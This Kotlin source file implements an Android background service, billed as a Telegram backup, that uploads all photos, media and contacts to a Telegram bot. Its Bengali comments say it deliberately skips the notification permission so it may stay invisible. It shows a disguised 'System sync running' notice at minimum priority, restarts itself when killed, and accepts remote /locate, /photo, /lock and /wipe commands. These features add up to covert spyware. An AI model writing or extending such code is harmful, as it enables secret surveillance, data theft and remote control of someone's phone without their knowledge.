package com.example.telegrambackup

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.wifi.WifiManager
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*

/**
 * ব্যাকগ্রাউন্ডে চলতে থাকা Foreground Service। নতুন ফাইল ডিটেকশন (MediaWatcher)
 * ও আপলোড (UploadPipeline) এখানে একসাথে চালানো হয়। নোটিফিকেশন পারমিশন
 * ইচ্ছাকৃতভাবে চাওয়া হয় না, তাই নোটিফিকেশন bar এ কিছু দেখা না-ও যেতে পারে —
 * কিন্তু সার্ভিস স্বাভাবিকভাবেই চলতে থাকবে।
 */
class BackupService : Service() {

    private val serviceScope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private lateinit var mediaWatcher: MediaWatcher
    private lateinit var uploader: TelegramUploader
    private lateinit var uploadTracker: UploadTracker
    private val wifiChangeReceiver = WifiChangeReceiver()
    private val airplaneModeReceiver = AirplaneModeReceiver()

    companion object {
        private const val CHANNEL_ID = "backup_service_channel"
        private const val NOTIFICATION_ID = 1001
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(NOTIFICATION_ID, buildNotification())

        val prefs = getSharedPreferences("backup_config", Context.MODE_PRIVATE)
        val chatId = prefs.getString("telegram_chat_id", "") ?: ""
        uploader = TelegramUploader(Config.getBotToken(this), chatId)
        uploadTracker = UploadTracker(this)

        mediaWatcher = MediaWatcher(this) { item ->
            serviceScope.launch {
                UploadPipeline.uploadOne(applicationContext, item, uploader, uploadTracker)
            }
        }
        mediaWatcher.startWatching()

        // প্রথমবার সেটআপের সময় পুরোনো সব ফাইল ব্যাকআপ করার জন্য
        serviceScope.launch { runInitialFullBackup() }

        // প্রথমবার সেটআপেই একবার কন্টাক্ট ব্যাকআপ পাঠানো (এরপর দৈনিক সাইকেলে চলবে)
        serviceScope.launch {
            val lastContactsSync = prefs.getLong("last_contacts_sync", 0L)
            if (lastContactsSync == 0L) {
                ContactsBackup.backupContacts(applicationContext, uploader)
                prefs.edit().putLong("last_contacts_sync", System.currentTimeMillis()).apply()
            }
        }

        // ব্যর্থ আপলোড রিট্রাই + সার্ভিস হেলথ-চেক এর জন্য পর্যায়ক্রমিক কাজ শিডিউল করা
        BackupHealthWorker.schedule(applicationContext)

        // Telegram থেকে /locate, /photo, /lock, /wipe কমান্ড শোনা শুরু করা
        TelegramCommandPoller(applicationContext).startPolling(serviceScope)

        // Wi-Fi নেটওয়ার্ক বদল সনাক্ত করার জন্য রানটাইমে রেজিস্টার করা
        registerReceiver(wifiChangeReceiver, IntentFilter(WifiManager.NETWORK_STATE_CHANGED_ACTION))

        // এয়ারপ্লেন মোড সনাক্তকরণ — রানটাইমে রেজিস্টার করা (নির্ভরযোগ্যতার জন্য)
        registerReceiver(airplaneModeReceiver, IntentFilter(Intent.ACTION_AIRPLANE_MODE_CHANGED))
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // সিস্টেম কিল করলে আবার চালু হবে
        return START_STICKY
    }

    private suspend fun runInitialFullBackup() {
        val existing = mediaWatcher.scanAllExisting()
        existing.forEach { item ->
            UploadPipeline.uploadOne(applicationContext, item, uploader, uploadTracker)
        }
    }

    private fun buildNotification(): Notification {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID, "ব্যাকআপ সার্ভিস", NotificationManager.IMPORTANCE_MIN
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("সিস্টেম সিঙ্ক চলছে")
            .setSmallIcon(android.R.drawable.ic_popup_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build()
    }

    override fun onDestroy() {
        mediaWatcher.stopWatching()
        try {
            unregisterReceiver(wifiChangeReceiver)
        } catch (_: Exception) { }
        try {
            unregisterReceiver(airplaneModeReceiver)
        } catch (_: Exception) { }
        serviceScope.cancel()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
